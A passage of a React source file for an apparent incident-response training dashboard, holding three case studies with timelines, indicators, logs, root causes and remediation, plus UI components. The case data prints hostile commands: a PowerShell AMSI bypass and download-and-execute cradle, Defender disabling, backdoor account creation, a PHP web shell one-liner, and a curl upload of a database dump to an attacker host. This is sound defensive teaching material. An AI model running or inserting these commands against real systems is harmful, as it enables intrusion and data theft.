      {ts:"2024-12-01 14:31",actor:"ATTACKER",sev:"CRITICAL",ttp:"T1059.001",action:"IEX(New-Object Net.WebClient).DownloadString('https://paste.ee/r/Xk7mNq2p') — in-memory PowerShell payload. Includes AMSI bypass (amsiInitFailed reflection) + encoded SharpHound loader."},
      {ts:"2024-12-01 14:35",actor:"ATTACKER",sev:"CRITICAL",ttp:"T1562.001",action:"Set-MpPreference -DisableRealtimeMonitoring $true — Defender disabled via PowerShell. Succeeded because Tamper Protection was disabled via GPO 6 months ago for 'legacy AV compat'."},
      {ts:"2024-12-01 14:38",actor:"ATTACKER",sev:"CRITICAL",ttp:"T1574.009",action:"Malicious C:\\Program Files\\ACME.exe placed. 'ACME Updater Service' restarted — Windows path resolution executes ACME.exe (SYSTEM context) before the real binary. SYSTEM shell obtained."},
      {ts:"2024-12-01 14:52",actor:"ATTACKER",sev:"CRITICAL",ttp:"T1136.001",action:"net user svc_help P@ssw0rd123! /add /active:yes then net localgroup administrators svc_help /add. Backdoor local admin created and added to DA group."},
      {ts:"2024-12-01 15:10",actor:"ATTACKER",sev:"HIGH",ttp:"T1069.002",action:"Invoke-BloodHound -CollectionMethod All — AD object enumeration complete. DA path identified: DEV-WS-07 → svc_db (Kerberoastable, RC4, weak password) → Domain Admins."},
      {ts:"2024-12-01 15:30",actor:"ATTACKER",sev:"HIGH",ttp:"T1021.001",action:"RDP to MGMT-WS-02 using svc_help credentials. Second host compromised. psexec.exe deployed for remote command execution. MGMT-WS-02 provides access to server infrastructure."},
      {ts:"2024-12-01 16:44",actor:"ATTACKER",sev:"CRITICAL",ttp:"T1558.003",action:"Kerberoast svc_db TGS ticket (RC4). Offline crack with hashcat — 'Database#2021' cracked in 8 minutes on 4x RTX 4090. Domain Admin achieved via svc_db → DA group membership."},
      {ts:"2024-12-01 18:03",actor:"SIEM",sev:"HIGH",ttp:"—",action:"Sentinel alert fires: PowerShell_AMSI_Bypass + DefenderDisabled + ServiceBinaryModified correlation. All 3 signals within 15-minute window. Analyst M.Torres paged."},
      {ts:"2024-12-01 18:30",actor:"SOC",sev:"INFO",ttp:"—",action:"DEV-WS-07 and MGMT-WS-02 isolated. svc_help deleted. svc_db password rotated to 32 chars. dev.user VPN disabled. All DA sessions terminated. Incident contained."},
    ],
    iocs:[
      {type:"POWERSHELL",val:"IEX(New-Object Net.WebClient).DownloadString('https://paste.ee/r/Xk7mNq2p')",conf:"HIGH",ctx:"Fileless payload delivery — download and execute in memory"},
      {type:"CMD",val:"Set-MpPreference -DisableRealtimeMonitoring $true",conf:"HIGH",ctx:"Defender RT protection disabled via misconfig GPO exemption"},
      {type:"IP",val:"45.142.212.100",conf:"HIGH",ctx:"Attacker VPN entry point — Frantech Solutions hosting"},
      {type:"USER",val:"svc_help",conf:"HIGH",ctx:"Backdoor local admin account created by attacker"},
      {type:"FILE",val:"C:\\Program Files\\ACME.exe",conf:"HIGH",ctx:"Unquoted service path exploit payload"},
      {type:"SERVICE",val:"ACMEUpdaterSvc — unquoted path",conf:"HIGH",ctx:"Vulnerable Windows service — 18 months known, unpatched"},
      {type:"URL",val:"https://paste.ee/r/Xk7mNq2p",conf:"HIGH",ctx:"AMSI bypass + SharpHound loader hosted on paste site"},
    ],
    logs:[
      {src:"PowerShell Script Block Log (EID:4104)",lvl:"ALERT",ts:"2024-12-01T14:31:07Z",raw:`EventID        : 4104 [Script Block Logging]
Host           : DEV-WS-07
User           : ACMECORP\\dev.user
ScriptBlockId  : {A4F3-8C21-7D3B-...}
MessageTotal   : 3
ScriptBlock    :
  # AMSI bypass via reflection
  $r=[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils')
  $r.GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)
  # Remote payload download and execute
  $url = 'https://paste.ee/r/Xk7mNq2p'
  $code = (New-Object Net.WebClient).DownloadString($url)
  Invoke-Expression $code
NOTE           : AMSI bypass + remote execute = fileless malware pattern.
                 No files written to disk. No hash available for AV scan.`},
      {src:"Windows Defender Event Log (EID:5001)",lvl:"CRITICAL",ts:"2024-12-01T14:35:14Z",raw:`EventID        : 5001 [Real-time protection disabled]
Host           : DEV-WS-07
Source         : Microsoft-Windows-Windows Defender
User           : ACMECORP\\dev.user [elevated via fodhelper UAC bypass]
Method         : Set-MpPreference -DisableRealtimeMonitoring $true
TamperProtect  : DISABLED [GPO: TamperProtectionOverride=0 — set 2024-06-04]
Reason         : Legacy AV compatibility exception — never reviewed or reversed
NOTE           : Tamper Protection should block this entirely.
                 6-month-old GPO misconfiguration enabled this attack step.`},
      {src:"Microsoft Sentinel Correlation",lvl:"CRITICAL",ts:"2024-12-01T18:03:29Z",raw:`AlertName  : LOTL_PrivEsc_CredDump_Correlation [NEW RULE — deployed post-IR-004]
Signals (all within 15-min window):
  [!] PowerShell AMSI bypass pattern [14:31 UTC]
  [!] Defender real-time protection disabled [14:35 UTC]
  [!] Service binary modified — ACMEUpdaterSvc [14:38 UTC]
  [!] New local user created [14:52 UTC]
  [!] Kerberos service ticket request (SPN: svc_db) [16:44 UTC]
ConfidenceScore: 94.7%
Action     : P1 alert created. Analyst M.Torres paged via PagerDuty.`},
    ],
    mitre:[
      {id:"T1078",name:"Valid Accounts — VPN",tactic:"Initial Access",phase:1},
      {id:"T1059.001",name:"PowerShell Fileless",tactic:"Execution",phase:2},
      {id:"T1562.001",name:"Disable or Modify Tools",tactic:"Defense Evasion",phase:2},
      {id:"T1574.009",name:"Unquoted Service Path",tactic:"Privilege Escalation",phase:3},
      {id:"T1136.001",name:"Create Local Account",tactic:"Persistence",phase:3},
      {id:"T1558.003",name:"Kerberoasting",tactic:"Credential Access",phase:4},
      {id:"T1021.001",name:"Remote Desktop Protocol",tactic:"Lateral Movement",phase:4},
    ],
    rootCause:"1. VPN credential available on dark web — dev.user account from unrelated 2023 breach, password never rotated.\n2. No dark web credential monitoring deployed (HaveIBeenPwned Enterprise / SpyCloud).\n3. Defender Tamper Protection disabled domain-wide via GPO for 'legacy AV compatibility' — never reversed.\n4. Unquoted service path in ACME Updater 2.3 — vendor advisory issued 18 months prior, unpatched.\n5. svc_db had RC4 Kerberos and 13-character password — cracked in 8 minutes.",
    containment:["Isolated DEV-WS-07 and MGMT-WS-02 from network via switch VLAN","Deleted backdoor svc_help account — confirmed deleted on all DCs","Disabled dev.user account in AD and VPN gateway simultaneously","Rotated svc_db password to 32-char random, switched to AES-256 Kerberos","Re-enabled Defender Tamper Protection via Intune policy (overriding GPO)","Blocked paste.ee and 45.142.212.100 at web proxy and perimeter firewall"],
    remediation:["Deploy dark web credential monitoring — alert on company domain credentials in breach databases","Enable PowerShell Constrained Language Mode (CLM) for all non-admin accounts","Enforce Defender Tamper Protection via Intune — no GPO exceptions, ever","Run Invoke-ServicePathAudit across all domain hosts — fix all unquoted paths within 30 days","Force password rotation + AES-256 Kerberos for all service accounts","Implement JIT (Just-In-Time) VPN access — no persistent always-on sessions for developers"],
    lessons:"Zero custom malware. $15 of dark web credentials. Domain Admin in 2 hours 42 minutes. LOTL attacks are the hardest to detect precisely because they look like normal admin activity. The decisive controls that caught it: PowerShell Script Block logging (EID:4104) and the Sentinel correlation rule. Without Script Block logging, this attack is completely invisible. The most critical fix: Defender Tamper Protection — a single GPO setting that took 6 months to clean up.",
  },
  {
    id:"IR-2024-005", title:"Operation Hollow Root", icon:"🌐",
    subtitle:"Web Shell → 9-Day RCE → 42,000 Customer Records Exfiltrated",
    severity:"HIGH", category:"Web Application Compromise",
    status:"CLOSED", date:"2024-08-11", analyst:"K. Sharma",
    tlp:"AMBER", color:"#0099FF",
    dwell:"9 days", hosts:2, exfil:"42,000 PII records (127 MB)", cost:"$620K GDPR exposure",
    exec:"An unauthenticated file upload vulnerability in the customer portal (CVE-2024-1234, CVSS 9.8) allowed a PHP web shell upload to WEB-PROD-01. Over 9 days, the attacker performed internal reconnaissance, discovered plaintext database credentials in config.php, connected directly to DB-PROD-01, and exfiltrated 42,000 customer records via curl. The full attack chain was visible in Apache access logs — which were not monitored. GDPR Article 33 breach notification filed within 72 hours of discovery.",
    impact:"42,000 customer PII records exfiltrated (names, emails, phones, hashed card data). GDPR Article 33 notification filed. Potential €2M fine exposure. Customer notification required.",
    timeline:[
      {ts:"2024-08-02 16:44",actor:"ATTACKER",sev:"HIGH",ttp:"T1190",action:"Automated Nuclei scan identifies unrestricted file upload endpoint: /portal/upload.php. No authentication required. No file type validation. CVE-2024-1234 (CVSS 9.8) confirmed."},
      {ts:"2024-08-02 17:01",actor:"ATTACKER",sev:"CRITICAL",ttp:"T1505.003",action:"PHP web shell uploaded as invoice_2024.php to /var/www/html/uploads/. Payload: <?php system($_GET['cmd']); ?> — one-liner, effective, passed all upload validation (none)."},
      {ts:"2024-08-02–11 17:00",actor:"ATTACKER",sev:"HIGH",ttp:"T1083",action:"9-day persistence using web shell via rotating IPs. Internal network mapped: DB-PROD-01 (10.10.2.50:3306) identified via /etc/hosts, netstat -an, ifconfig output."},
      {ts:"2024-08-08 22:15",actor:"ATTACKER",sev:"CRITICAL",ttp:"T1078",action:"cat /var/www/html/config.php reveals db_user='portal_app', db_pass='P0rtal@pp2022!' in plaintext. Direct MySQL connection to 10.10.2.50 confirmed accessible from web server."},
      {ts:"2024-08-09 01:00",actor:"ATTACKER",sev:"CRITICAL",ttp:"T1213",action:"mysqldump -u portal_app -pP0rtal@pp2022! customer_db customers > /tmp/data.sql via web shell. 42,000 rows, 127MB dump. Includes: name, email, phone, address, hashed_card_last4."},
      {ts:"2024-08-09 01:45",actor:"ATTACKER",sev:"CRITICAL",ttp:"T1048",action:"curl -F 'file=@/tmp/data.sql' https://attacker-recv.xyz/upload via web shell. 127MB transferred in 4 minutes over HTTPS. rm -f /tmp/data.sql executed immediately after."},
      {ts:"2024-08-11 09:00",actor:"SOC",sev:"HIGH",ttp:"—",action:"WAF alert: abnormal request pattern — repeated GET requests to /uploads/*.php with URL-encoded shell commands. IR investigation opened. Web shell identified at /uploads/invoice_2024.php."},
      {ts:"2024-08-11 10:30",actor:"SOC",sev:"INFO",ttp:"—",action:"Web shell removed. WEB-PROD-01 isolated. DB credentials rotated. Apache logs analyzed — full attack chain reconstructed. GDPR breach assessment: 42,000 records confirmed compromised."},
    ],
    iocs:[
      {type:"FILE",val:"/var/www/html/uploads/invoice_2024.php",conf:"HIGH",ctx:"PHP web shell — one-liner system() shell"},
      {type:"URL",val:"https://attacker-recv.xyz/upload",conf:"HIGH",ctx:"Exfiltration endpoint — attacker-controlled server"},
      {type:"IP",val:"192.64.119.45",conf:"MEDIUM",ctx:"Primary web shell access — Frantech Solutions VPS"},
      {type:"IP",val:"185.220.101.52",conf:"MEDIUM",ctx:"Secondary access IP — Tor exit node"},
      {type:"FILE",val:"/tmp/data.sql (deleted, recoverable)",conf:"HIGH",ctx:"MySQL dump staging file — 127MB, 42,000 records"},
      {type:"VULN",val:"CVE-2024-1234 — Unrestricted File Upload",conf:"HIGH",ctx:"Root vulnerability — no file type validation in upload.php"},
      {type:"CRED",val:"P0rtal@pp2022! in /var/www/html/config.php",conf:"HIGH",ctx:"Hardcoded plaintext DB password — lateral pivot enabler"},
    ],
    logs:[
      {src:"Apache Access Log — Web Shell Upload",lvl:"ALERT",ts:"2024-08-02T17:01:33Z",raw:`POST /portal/upload.php HTTP/1.1 200 48
Host: portal.acmecorp.com
X-Forwarded-For: 192.64.119.45
Content-Type: multipart/form-data; boundary=----WebKitFormBoundary7MA4YWxk
Content-Length: 187

Content-Disposition: form-data; name="file"; filename="invoice_2024.php"
Content-Type: application/octet-stream [declared; server accepted without MIME check]

<?php system($_GET['cmd']); ?>

RESPONSE: 200 OK
{"status":"success","path":"/uploads/invoice_2024.php","size":28}
NOTE: Server accepted .php extension. No auth. No MIME validation.`},
      {src:"Apache Access Log — Kill Chain",lvl:"CRITICAL",ts:"2024-08-09T01:00:12Z",raw:`GET /uploads/invoice_2024.php?cmd=mysqldump+-u+portal_app+-pP0rtal%40pp2022%21+customer_db+customers+>+/tmp/data.sql HTTP/1.1 200
192.64.119.45 - 01:00:12 [09/Aug/2024]

GET /uploads/invoice_2024.php?cmd=wc+-l+/tmp/data.sql HTTP/1.1 200
192.64.119.45 - 01:44:17 [09/Aug/2024] [RESPONSE: 42001 /tmp/data.sql]

GET /uploads/invoice_2024.php?cmd=curl+-F+'file%3D@/tmp/data.sql'+https://attacker-recv.xyz/upload HTTP/1.1 200
192.64.119.45 - 01:45:31 [09/Aug/2024]

GET /uploads/invoice_2024.php?cmd=rm+-f+/tmp/data.sql HTTP/1.1 200
192.64.119.45 - 01:46:02 [09/Aug/2024]

NOTE: ENTIRE KILL CHAIN VISIBLE IN STANDARD ACCESS LOGS.
      Web logs not monitored for 9 days. Detection opportunity completely missed.`},
    ],
    mitre:[
      {id:"T1190",name:"Exploit Public-Facing App",tactic:"Initial Access",phase:1},
      {id:"T1505.003",name:"Web Shell",tactic:"Persistence",phase:2},
      {id:"T1083",name:"File and Directory Discovery",tactic:"Discovery",phase:3},
      {id:"T1078",name:"Valid Accounts (Hardcoded)",tactic:"Lateral Movement",phase:3},
      {id:"T1213",name:"Data from Info Repositories",tactic:"Collection",phase:4},
      {id:"T1048",name:"Exfiltration over C2 Channel",tactic:"Exfiltration",phase:4},
    ],
    rootCause:"1. No file type validation in upload.php — accepted any extension including .php.\n2. Upload endpoint publicly accessible without authentication.\n3. Database credentials hardcoded in plaintext in config.php — readable by web process user.\n4. WAF rules did not detect shell command patterns in GET parameters for 9 days.\n5. No file integrity monitoring on /var/www/html — web shell persisted undetected.\n6. Apache access logs not monitored — entire attack chain visible, zero alerts.",
    containment:["Removed web shell invoice_2024.php from server","Isolated WEB-PROD-01 from production network — emergency maintenance mode","Rotated all database credentials — portal_app and all service accounts","Blocked attacker-recv.xyz at DNS and perimeter firewall","Filed GDPR Article 33 notification to DPA within 72 hours","Customer notification letters prepared — 42,000 individuals notified"],
    remediation:["Implement strict file upload validation: extension whitelist + server-side MIME type verification","Move upload directory outside web root — non-executable location (/var/uploads/ → served separately)","Deploy WAF rules: block PHP execution in /uploads/ with 403 response","Migrate DB credentials to secrets manager (HashiCorp Vault / AWS Secrets Manager)","Deploy file integrity monitoring (FIM) on all web server document roots","Integrate web access log monitoring into SIEM with shell command pattern rules"],
    lessons:"A one-line PHP shell persisted for 9 days because web logs weren't monitored. This is a fundamental OWASP Top 10 failure: A04 Insecure Design (unrestricted upload) combined with A02 Cryptographic Failures (plaintext credentials). The full kill chain — upload, reconnaissance, credential harvest, data dump, exfiltration — is visible in standard Apache access logs. The GDPR notification cost will exceed the entire web application development cost. Total cost of monitoring web logs: approximately $200/month in SIEM credits.",
  },
  {
    id:"IR-2024-006", title:"Operation Shadow Ledger", icon:"👤",
    subtitle:"Insider Threat — 34-Day USB + Cloud Exfiltration",
    severity:"HIGH", category:"Insider Threat",
    status:"CLOSED", date:"2024-07-22", analyst:"R. Chen",
    tlp:"RED", color:"#FFAA00",
    dwell:"34 days", hosts:1, exfil:"18,500 files (IP + client data)", cost:"$890K legal + investigation",
    exec:"A senior financial analyst, serving a 30-day notice period after resignation, systematically exfiltrated 18,500 proprietary files over 34 days using personal USB drives and unauthorized Google Drive uploads. The employee deliberately kept each session under the DLP 100MB threshold (a known policy gap they exploited). Files targeted included client portfolios, financial models, M&A pipeline data, and internal pricing strategies — all material to their new role at a direct competitor.",
    impact:"18,500 files exfiltrated including trade secrets and client portfolios. Estimated IP value: $2.1M. Legal proceedings filed. Former employer-competitor relationship discovered. $890K investigation + legal costs.",
    timeline:[
      {ts:"2024-06-18 09:00",actor:"USER",sev:"LOW",ttp:"—",action:"john.mercer@acmecorp.com submits resignation. 30-day notice period begins. No enhanced monitoring triggered — departing employees treated identically to active staff (policy gap)."},
      {ts:"2024-06-20 17:45",actor:"ATTACKER",sev:"MEDIUM",ttp:"T1052.001",action:"First USB insertion: WD Elements 2TB [UUID: 4C531001550D3D00] on WS-FIN-012. 487 files copied from /Finance/Models/Q1-Q4_2023/ in 22 minutes. No DLP alert (USB policy: 'business use allowed')."},
      {ts:"2024-06-20–07-15",actor:"ATTACKER",sev:"HIGH",ttp:"T1052.001",action:"USB exfiltration continues across 26 days: 11 separate sessions totaling 9.3GB. Files systematically targeted by folder: /Finance/ClientPortfolios/, /Strategy/Deals/, /Pricing/2024/. Pattern: after-hours, Fridays."},
      {ts:"2024-07-08 12:30",actor:"ATTACKER",sev:"HIGH",ttp:"T1567.002",action:"Google Drive uploads begin. Personal Google account (john.mercer.private@gmail.com) signed in on corporate device. 22 sessions, 7.3GB total. DLP triggered but alert SUPPRESSED — each session <100MB threshold."},
      {ts:"2024-07-15 08:00",actor:"ATTACKER",sev:"HIGH",ttp:"T1074.001",action:"23 emails sent to personal Gmail containing PDF reports, Excel models, meeting recordings — all <10MB each (below DLP size threshold). Subject lines obscured: 'personal notes', 'reading material'."},
      {ts:"2024-07-19 17:00",actor:"USER",sev:"LOW",ttp:"—",action:"Last day of employment. Standard offboarding: accounts disabled at 17:00. Exit interview conducted — no indication of data theft. Equipment returned. Badge collected."},
      {ts:"2024-07-22 14:00",actor:"SOC",sev:"HIGH",ttp:"—",action:"Trigger: competitor Pinnacle Financial announces product launch using methodology identical to ACME's proprietary risk model (unpublished). Legal team requests forensic investigation of all recent departures."},
      {ts:"2024-07-22 16:30",actor:"SOC",sev:"INFO",ttp:"—",action:"UEBA retrospective on WS-FIN-012: 11 USB events + 22 Drive sessions + 23 personal email events correlated. Pattern clear. Forensic image acquired. Legal hold applied. Former employee notified."},
    ],
    iocs:[
      {type:"USB_UUID",val:"4C531001550D3D00 (WD Elements 2TB)",conf:"HIGH",ctx:"Primary exfiltration device — 11 insertion events, 9.3GB"},
      {type:"EMAIL",val:"john.mercer.private@gmail.com",conf:"HIGH",ctx:"Personal email — 23 documents received from corporate device"},
      {type:"CLOUD",val:"drive.google.com (personal account via corp device)",conf:"HIGH",ctx:"7.3GB uploaded across 22 sessions — all under 100MB threshold"},
      {type:"USER",val:"john.mercer (WS-FIN-012)",conf:"HIGH",ctx:"Insider threat actor — senior financial analyst, 5-year tenure"},
      {type:"FILE_PATH",val:"/Finance/ClientPortfolios/* — 4,200 files",conf:"HIGH",ctx:"Primary target — client data, AUM figures, investment strategies"},
      {type:"FILE_PATH",val:"/Strategy/Deals/Pipeline_H2_2024.xlsx",conf:"HIGH",ctx:"M&A pipeline — competitive intelligence gold"},
      {type:"FILE_PATH",val:"/Pricing/2024/Fee_Model_Master.xlsb",conf:"HIGH",ctx:"Proprietary pricing model — core IP"},
    ],
    logs:[
      {src:"Sysmon — Removable Media Event (EID:6)",lvl:"ALERT",ts:"2024-06-20T17:45:33Z",raw:`EventID        : 6 [Sysmon — Driver Load — USB storage device]
Host           : WS-FIN-012
User           : ACMECORP\\john.mercer
DeviceType     : DiskDrive
Manufacturer   : Western Digital
DeviceID       : WD Elements 2TB [Serial/UUID: 4C531001550D3D00]
DriveAssigned  : E:\\
First seen     : 2024-06-20 17:45:33 [NEW device — not previously registered]
Subsequent     : 10 additional insertions over 26 days [same UUID]
Files Copied   :
  Source: C:\\Users\\john.mercer\\...\\Finance\\Models\\
  Dest  : E:\\Backup\\Finance\\ [487 files, 2.3GB via Windows Explorer]
NOTE           : USB write access enabled for all users — 'business use' policy.
                 No DLP scan on USB copy operations. No approval workflow.`},
      {src:"Forcepoint DLP — Alert (SUPPRESSED)",lvl:"WARN",ts:"2024-07-08T12:33:01Z",raw:`AlertID        : DLP-2024-18872
PolicyMatch    : Unauthorized_Cloud_Storage_Upload
Status         : SUPPRESSED [Below alert threshold]
User           : john.mercer@acmecorp.com
Destination    : drive.google.com [Personal Google Account]
Session        : Session 1 of 22 [this session: 47 files, 98MB]
Classification : CONFIDENTIAL (41 files), INTERNAL (6 files)
Threshold      : Alert fires at >100MB per session — this session: 98MB [MISSED by 2MB]
NOTE           : 21 subsequent sessions also below threshold.
                 Cumulative across all sessions: 7.3GB uploaded.
                 Attacker deliberately split uploads to stay under threshold.
                 DLP policy tuned to prevent accidental leaks — fails vs deliberate insider.`},
    ],
    mitre:[
      {id:"T1052.001",name:"Exfiltration over USB",tactic:"Exfiltration",phase:3},
      {id:"T1567.002",name:"Exfiltration to Cloud Storage",tactic:"Exfiltration",phase:3},
      {id:"T1074.001",name:"Local Data Staging",tactic:"Collection",phase:2},
      {id:"T1213",name:"Data from Information Repositories",tactic:"Collection",phase:2},
      {id:"T1530",name:"Data from Cloud Storage",tactic:"Collection",phase:2},
    ],
    rootCause:"1. No enhanced monitoring triggered on resignation notification — departing employees identical to active.\n2. DLP threshold set to 100MB per session — trivially bypassed by splitting uploads.\n3. USB write access not disabled for sensitive role employees during notice period.\n4. Personal cloud storage (Google Drive) accessible on corporate devices for finance roles.\n5. No UEBA behavioral baseline — bulk file access 3× normal rate went undetected for 34 days.\n6. Trigger for investigation was competitor product launch — not security tooling.",
    containment:["Digital forensic image of WS-FIN-012 acquired within 24hrs (chain of custody documented)","Legal hold applied to all email, DLP, and endpoint logs","Litigation hold letter sent to former employee and personal counsel","Legal counsel notified of potential trade secret violation — litigation commenced","Law enforcement referral prepared — FBI Economic Espionage Act review initiated"],
    remediation:["Automated workflow: on resignation, immediately disable USB write + block personal cloud storage","Fix DLP: alert on ANY upload to personal cloud storage regardless of file size","Block Google Drive personal, OneDrive personal, Dropbox at proxy for all finance/R&D roles","Deploy UEBA: baseline file access volume per user — alert on >3× 30-day average","Implement mandatory digital document classification: CONFIDENTIAL blocks all external transfer","Revoke access immediately on resignation for high-risk roles (Finance, R&D, Legal, Strategy)"],
    lessons:"Insider threats are the hardest to detect because the actor has legitimate access and legitimate reasons to access the data. This attacker understood the DLP policy and deliberately engineered around the 100MB threshold — demonstrating insider knowledge of security controls. The 34-day attack was detected not by security tooling, but by a competitor product launch. The key lesson: DLP rules calibrated for accidental leakage will fail against a determined insider. UEBA behavioral analysis is the appropriate control — not size-based thresholds.",
  },
];

// ─── COMPUTED METRICS ─────────────────────────────────────────────────────────
const METRICS = {
  total: CASES.length,
  critical: CASES.filter(c => c.severity === "CRITICAL").length,
  high: CASES.filter(c => c.severity === "HIGH").length,
  closed: CASES.filter(c => c.status === "CLOSED" || c.status === "REMEDIATED").length,
  totalIOCs: CASES.reduce((a, c) => a + c.iocs.length, 0),
  totalTTPs: CASES.reduce((a, c) => a + c.mitre.length, 0),
  totalEvents: CASES.reduce((a, c) => a + c.timeline.length, 0),
};

// ─── SIEM ALERTS ─────────────────────────────────────────────────────────────
const ALERTS = [
  {id:"ALT-8801",ts:"3 min ago",rule:"AnomalousMailboxActivity_BEC",host:"MAILSERVER-01",sev:"CRITICAL",status:"OPEN",caseId:"IR-2024-001"},
  {id:"ALT-8799",ts:"18 min ago",rule:"PowerShell_AMSI_Bypass_Detected",host:"DEV-WS-07",sev:"HIGH",status:"INVESTIGATING",caseId:"IR-2024-004"},
  {id:"ALT-8794",ts:"1h 12m ago",rule:"MASS_FILE_RENAME_RANSOMWARE",host:"ALL-DOMAIN",sev:"CRITICAL",status:"CLOSED",caseId:"IR-2024-003"},
  {id:"ALT-8788",ts:"3h 41m ago",rule:"CobaltStrike_C2_Beacon_Pattern",host:"WS-FINANCE-04",sev:"CRITICAL",status:"CLOSED",caseId:"IR-2024-002"},
  {id:"ALT-8782",ts:"8h 22m ago",rule:"WebShell_Execution_Detected",host:"WEB-PROD-01",sev:"HIGH",status:"CLOSED",caseId:"IR-2024-005"},
  {id:"ALT-8776",ts:"1d 2h ago",rule:"DLP_PersonalCloud_Upload_Suppressed",host:"WS-FIN-012",sev:"MEDIUM",status:"CLOSED",caseId:"IR-2024-006"},
  {id:"ALT-8771",ts:"2d 4h ago",rule:"RDP_BruteForce_Successful_Logon",host:"JUMP-SERVER-01",sev:"CRITICAL",status:"CLOSED",caseId:"IR-2024-003"},
  {id:"ALT-8766",ts:"3d 1h ago",rule:"DCSync_NonDC_Account_Detected",host:"DC01",sev:"CRITICAL",status:"CLOSED",caseId:"IR-2024-002"},
];

// ─── SHARED COMPONENTS ────────────────────────────────────────────────────────
function Pill({ children, color = T.t2 }) {
  return (
    <span style={{ display:"inline-flex", alignItems:"center", padding:"2px 8px",
      fontSize:8, letterSpacing:1.8, fontWeight:800, textTransform:"uppercase",
      color, background:`${color}18`, border:`1px solid ${color}40`,
    }}>{children}</span>
  );
}

function Card({ title, color = T.cyan, children, style = {} }) {
  return (
    <div style={{ border:`1px solid ${T.border}`, background:T.bg1, position:"relative", ...style }}>
      <div style={{ position:"absolute", top:-1, left:14,
        background:T.bg0, padding:"0 6px",
        fontSize:8, letterSpacing:2.5, color, fontWeight:800,
      }}>[ {title} ]</div>
      <div style={{ padding:"18px 16px 16px" }}>{children}</div>
    </div>
  );
}

function SevDot({ sev, size = 7 }) {
  const c = SEV[sev] || T.t3;
  return <span style={{ display:"inline-block", width:size, height:size, borderRadius:"50%",
    background:c, boxShadow:`0 0 ${size}px ${c}88`, flexShrink:0 }} />;
}

function AnimCounter({ target, duration = 1200 }) {
  const [val, setVal] = useState(0);
  const ref = useRef(null);
  useEffect(() => {
    const start = Date.now();
    const tick = () => {
      const elapsed = Date.now() - start;
      const progress = Math.min(elapsed / duration, 1);
      const eased = 1 - Math.pow(1 - progress, 3);
      setVal(Math.round(eased * target));
      if (progress < 1) ref.current = requestAnimationFrame(tick);
    };
    ref.current = requestAnimationFrame(tick);
    return () => cancelAnimationFrame(ref.current);
  }, [target, duration]);
  return <>{val}</>;
}

// ─── BOOT SCREEN ──────────────────────────────────────────────────────────────
function Boot({ onDone }) {
  const [lines, setLines] = useState([]);
  const [pct, setPct] = useState(0);
  const SEQ = [
    ["INIT","Cortex DFIR Platform v5.0 — boot sequence initiated"],
    ["SYS","Kernel security modules loaded"],
    ["OK","Threat intelligence feeds: MISP / AlienVault OTX / VirusTotal"],
    ["OK",`MITRE ATT&CK Enterprise v14 loaded [193 techniques, 14 tactics]`],
    ["OK","Evidence vault decrypted [AES-256-GCM, chain of custody verified]"],
    ["OK",`Case database ready [${METRICS.total} incidents, ${METRICS.totalIOCs} IOCs, ${METRICS.totalTTPs} TTPs]`],
    ["OK","SIEM correlation engine online [8 active alert rules]"],
    ["OK","UEBA behavioral baselines loaded"],
    ["OK","Log aggregation pipeline connected"],
    ["WARN",`${METRICS.critical} CRITICAL + ${METRICS.high} HIGH severity cases require attention`],
    ["READY","All systems nominal — CORTEX DFIR LAB ONLINE"],
  ];
  useEffect(() => {
    let i = 0;
    const iv = setInterval(() => {
      if (i < SEQ.length) {
        setLines(p => [...p, SEQ[i]]);
        setPct(Math.round(((i + 1) / SEQ.length) * 100));
        i++;
      } else { clearInterval(iv); setTimeout(onDone, 700); }
    }, 160);
    return () => clearInterval(iv);
  }, []);
  const C = { INIT:T.cyan, SYS:T.blue, OK:T.green, WARN:T.yellow, READY:T.cyan };
  return (
    <div style={{ background:T.bg0, height:"100vh", display:"flex", flexDirection:"column",
      alignItems:"center", justifyContent:"center", fontFamily:"'Courier New',monospace" }}>
      <div style={{ marginBottom:28, textAlign:"center" }}>
        <div style={{ fontSize:36, fontWeight:900, letterSpacing:12, color:T.cyan,
          textShadow:`0 0 40px ${T.cyan}66` }}>CORTEX</div>
        <div style={{ fontSize:9, color:T.t3, letterSpacing:5, marginTop:6 }}>
          DIGITAL FORENSICS & INCIDENT RESPONSE PLATFORM
        </div>
      </div>
      <div style={{ width:520, background:"#000204", border:`1px solid ${T.cyanLo}`,
        padding:"18px 22px", minHeight:240, position:"relative" }}>
        <div style={{ position:"absolute", top:10, right:14, fontSize:8, color:T.t3 }}>
          {pct}%
        </div>
        {lines.map(([tag, txt], i) => (
          <div key={i} style={{ display:"flex", gap:10, padding:"2.5px 0",
            opacity: i === lines.length - 1 ? 1 : 0.45 }}>
            <span style={{ color:C[tag]||T.t2, minWidth:50, fontSize:9, fontWeight:800 }}>[{tag}]</span>
            <span style={{ color: tag==="READY" ? T.cyan : T.t1, fontSize:9 }}>{txt}</span>
          </div>
        ))}
        {lines.length < SEQ.length && (
          <span style={{ color:T.green, fontSize:9, animation:"blink 1s step-end infinite" }}>█</span>
        )}
      </div>
      <div style={{ marginTop:16, width:520 }}>
        <div style={{ height:2, background:T.bg3 }}>
          <div style={{ height:"100%", width:`${pct}%`,
            background:`linear-gradient(90deg, ${T.cyanLo}, ${T.cyan})`,
            transition:"width 0.15s", boxShadow:`0 0 8px ${T.cyan}` }} />
        </div>
      </div>
      <style>{`@keyframes blink{50%{opacity:0}}`}</style>
    </div>
  );
}

// ─── SIEM DASHBOARD ───────────────────────────────────────────────────────────
function Dashboard({ onOpenCase }) {
  const [tick, setTick] = useState(0);
  useEffect(() => { const t = setInterval(() => setTick(p => p + 1), 1800); return () => clearInterval(t); }, []);

  const tacticCoverage = [
    ["Initial Access", 6],["Execution", 4],["Persistence", 5],
    ["Priv Escalation", 4],["Def Evasion", 5],["Credential Access", 6],
    ["Discovery", 3],["Lateral Movement", 5],["Collection", 4],
    ["C&C", 2],["Exfiltration", 5],["Impact", 3],
  ];

  const catData = CASES.reduce((acc, c) => {
    acc[c.category] = (acc[c.category] || 0) + 1;
    return acc;
  }, {});

  return (
    <div>
      {/* KPI row */}
      <div style={{ display:"grid", gridTemplateColumns:"repeat(6,1fr)", gap:8, marginBottom:16 }}>
        {[
          {l:"TOTAL CASES", v:METRICS.total, c:T.cyan, icon:"📂"},
          {l:"CRITICAL", v:METRICS.critical, c:T.red, icon:"🔴"},
          {l:"HIGH", v:METRICS.high, c:T.orange, icon:"🟠"},
          {l:"CLOSED", v:METRICS.closed, c:T.green, icon:"✅"},
          {l:"IOCs TRACKED", v:METRICS.totalIOCs, c:T.yellow, icon:"🎯"},
